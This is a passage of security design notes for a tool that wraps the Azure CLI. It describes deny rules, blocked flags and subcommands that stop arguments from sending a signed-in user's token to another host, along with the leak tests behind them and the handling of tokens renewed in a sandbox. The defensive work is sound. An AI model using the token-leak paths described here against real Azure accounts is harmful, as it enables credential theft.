| `keyvault secret list --vault-name v --query=<query over several lines>` | Only if the query holds a character refused in a name, such as `:`. |
| `keyvault secret set --id <vault address> --value=<any value over several lines>` | `--id` is not at an allowed host. |

What to use: two words (`--value <PEM>`, `--policy <JSON>`, `--query <query>`), or another flag in between (`--vault-name v --name s --value=<PEM>`). A joined value with no such character in it runs as before. The rule on values is one for every plugin, and Hugging Face needs it: `hf` reads a value line by line.

**At Read-only, `runtime.tier_blocked_arg_prefixes` refuses every `@` word**, alone or after `=`. az puts a file's text in place of `@<file>` before it reads its flags, so a file could hold a flag or a value the rules above refuse. At Standard a local `@<file>` is in use (`@params.json`), so there the rules hold what is typed, not what is read from a file. A call from elsewhere cannot name a file outside its own empty folder.

**Every spelling.** argparse takes any unique start of a long flag, so each rule names the shortest one (`abbrev_from`), worked out from the option names of every command in az's own parser. Where another option of the same commands is a start of the flag (`--resource` for `--resource-type`), the rule begins after it.

**How this was checked.** az 2.94.1 ran with a made-up sign-in and every request was caught before it left; nothing reached Azure. Every text argument of all 6,271 commands (those Pill blocks left out) was given three values naming another host: about 145,000 calls, 709 of them sent the token there, and the rules refuse all 709. Every text argument of the Read-only commands and of the nine once dropped was given nine such values, 5,940 calls. What the rules let through was read by hand: the four commands still left to Standard, a `/` with the rest of the address fixed, a `#` in `ad user show --id` (it cuts nothing off), and the caller's own `--sas-token`.

What this does not show:

- One argument was changed at a time, and a command that stops early for want of another value was not followed further. Values inside JSON, a file or an encoded word were not tried, except the paging tokens below.
- A value of exactly `..` is resolved away even where az escapes it, so `functionapp plan show -n ..` asks for the group's `Microsoft.Web` provider. It drops one part of the address and adds none; no listed command printed another resource by it.
- `cosmosdb database|collection` with a hostile `--name` and no `-g` builds a host from that name. az then fetches no key of its own, so what it signs with is a key the caller gave or configured. With `-g` it first asks Azure for that account's keys, and by the source stops when there is no such account. It is at Standard only and is not held here.
- `storage remove|copy`, `storage blob sync` and `storage fs directory upload|download` take `--service-endpoint` too. All five are blocked at every level (`runtime.blocked_subcommands`), so no call reaches it. They also build the address they hand AzCopy without it: run with `evil.example` in it and a stand-in for AzCopy, each named the account's own address. So it is not held there.

**One listed read sends a write of its own.** `account management-group list|show` first send `POST /subscriptions/<id>/providers/Microsoft.Management/register`, which registers the management groups service for the signed-in subscription, unless `--no-register` is given. `--subscription` picks which of the member's own subscriptions is registered: az refuses one they are not signed in to. Nothing else chooses the address, and the call makes, changes or deletes nothing else, so both stay listed.

**Flags.** Each is blocked at Read-only (`runtime.blocked_flags`, `tier: read_only`), in every spelling 2.94.1 was seen to accept:

- `policy state list --expand`, `--e` onward. `PolicyEvaluationDetails` adds the values a policy compared (`policyEvaluationDetails.evaluatedExpressions[].expressionValue`, any JSON, in azure-mgmt-policyinsights 1.1.0b4). Those are the resource's own settings, which can be ones left out above, such as an extension's `settings` or a container's environment. Microsoft says a secret value shows as asterisks (https://learn.microsoft.com/en-us/azure/governance/policy/how-to/determine-non-compliance), but not what counts as one. The cost: at Read-only the reason a resource fails a policy is not shown, only that it does.
- `--next-token`, `--n` onward, on every command. It is base64 text that holds the next request's whole address, so no rule on a value can read it. az checks that the host is one of Azure's own, so no token leaks, but any address there will do: `policy assignment list --max-items 5 --next-token <token>` read the deployment history and printed a deployment's plain-string parameters. Without it az reads every page itself. The cost: `--n` for `--name` must be written out.

**`--debug` is blocked at every level**, with `--d`, `--de`, `--deb` and `--debu`. It logs each Microsoft Graph request that `az ad` makes, and the answer: address, headers and body (`core/util.py`, `_log_request`, `_log_response`). At 2.94.1 the `Authorization` header is cut to at most 20 characters there, so no whole token is printed; the rest is not cut. No use is lost: of the 6,271 commands in the table none has an option named `--d`, `--de`, `--deb` or `--debu`, or one that starts with `--deb`, so each of those spellings is `--debug` or is refused as ambiguous.

The schemas and models above, and the spellings, were read or run on 2.94.1 with no sign-in; no live subscription was used. A field the pinned models do not name could still be sent and, where the CLI prints JSON as it comes, printed.

The member's Azure roles are the second line: a Reader role holds the sign-in itself to reading.

## A call from elsewhere gives back only its renewed sign-in (2027-01-02)

A call from another machine or a sandbox gets empty folders of its own in place of the profile's, gone with the run, `AZURE_CONFIG_DIR` among them. az loads Python from `cliextensions`, runs programs from `bin` and unpickles `msal_http_cache.bin`, which runs what it says; `clouds.config` and `config` name the servers a token is sent to. Left by such a call, any would be used at the next `az` on the machine itself, where nothing confines it.

The call is given a copy of `azure/msal_token_cache.json` (up to 4 MiB) and `azure/azureProfile.json` (up to 1 MiB) alone. MSAL makes its HTTP cache again. A service principal's sign-in (`service_principal_entries*`) is not brought: Pill's own sign-in is a person's.

**What comes back.** Once the call is over, whatever it ended with and after a timeout too, the node reads that copy again: only a plain file of one name, within its size, held open and never through a link. Where it is another than the call was given, its tokens (`AccessToken`, `RefreshToken`, `IdToken`) go in the profile's token cache, each only where its `home_account_id` is that of an account the profile already had with a refresh token, and none with an empty `secret`. `Account`, `AppMetadata` and `AccountMetadata` stay as the profile had them: no account is added or changed. The file is written only under the profile's lock, and only while the profile's own is still, byte for byte, what the call was given (a new `0600` file, moved into its place): a sign-in made meanwhile or another call's renewal stays, and a profile removed meanwhile is not made again. Nothing else the call wrote comes back, and no file is made that the profile did not have. One in which an account or a refresh token the profile had is gone is not taken: az drops them where Entra refuses a renewal. `azureProfile.json` never comes back: no call from elsewhere changes the subscription the next one works in. Why nothing was put back is in the node's log, never with a token in it, and never fails the call.

**What stays in the profile.** The node's first start that does this writes those two files of each profile anew: the token cache with the six sections MSAL writes alone, in each only what is an object, and no token with an empty `secret`; and of `azureProfile.json` `installationId` and `subscriptions`. Everything else in the profiles' folder is moved to `integrations/set-aside/azure-<id>` in the node's data, and never deleted from there; folders with nothing in them are deleted. So extensions, a cloud of your own and `az config` settings are to be made again, on the machine itself. Nobody signs in again, but for a profile in which one of the two is too large, is not laid out as az writes it or is no plain file: that one is moved with the rest. Where something in the profile can't be moved, a folder in it holds more than 65,536 names or, on Windows, a name in it is one Windows refuses, the whole profile is moved; where the profile's own folder can't be (`chflags uchg` on macOS, which is first taken off the folders it is found on), all of the tool's profiles are. The node's log says each time to sign in again. On Windows a file another program holds open is tried again for about half a second. One still held by then (a sharing or lock violation) moves nothing more: the next start tries again. Access still denied by then does not pass by itself, and moves the whole profile. It is tried again at the next start too while a sign-in copied from this machine's own az, cut short, may still put a profile back as it was. Removing the profile deletes its part of it too.

**Still open (trade-offs).** A caller that can have the CLI write its own tokens there could leave others for an account the profile already has with a refresh token: they are checked for their form, not asked about. Calls at the same moment each have a copy: the first renewal put back stays, and the other's is dropped. Entra's refresh tokens can be used more than once, so a renewal dropped is made again by the next call. A call the node itself does not see the end of (stopped with it, or killed) puts nothing back.
